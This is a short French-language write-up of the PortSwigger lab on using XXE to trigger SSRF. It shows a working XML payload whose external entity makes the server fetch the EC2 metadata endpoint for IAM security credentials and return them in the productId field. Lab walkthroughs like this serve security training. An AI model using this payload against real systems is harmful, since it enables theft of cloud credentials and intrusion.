---
icon: file-code
---

# XXE pour réaliser des attaques SSRF

### Exploiting XXE to perform SSRF attacks

{% embed url="https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-perform-ssrf" %}

Exploiter une vulnérabilité XXE dans la fonctionnalité **« Check stock »** qui accepte de l'XML, afin de provoquer une requête SSRF vers le point de métadonnées EC2 ([http://169.254.169.254/](http://169.254.169.254/)) et récupérer la clé secrète IAM du serveur.

Le serveur du labo simule un endpoint de métadonnées EC2 accessible à l'adresse par défaut `http://169.254.169.254/`. En injectant une entité externe dans le XML envoyé au parser vulnérable, on peut forcer le serveur à lire l'URL interne et renvoyer son contenu dans la réponse.

#### XML de départ

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
 <productId>
  4
 </productId>
 <storeId>
  1
 </storeId>
</stockCheck>
```
{% endcode %}

#### Payload XXE utilisé pour effectuer la SSRF

Déclaration d'une entité externe pointant vers l'endpoint de métadonnées IAM, puis inclusion de cette entité dans le champ reflété (`productId`) :

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">]>
<stockCheck>
  <productId>
  &myFile;
  </productId>
<storeId>
  1
  </storeId>
</stockCheck>
```

<figure><img src="../../.gitbook/assets/{79E922E8-7ACF-4E42-B7DC-AC47AA55193D}.png" alt=""><figcaption></figcaption></figure>
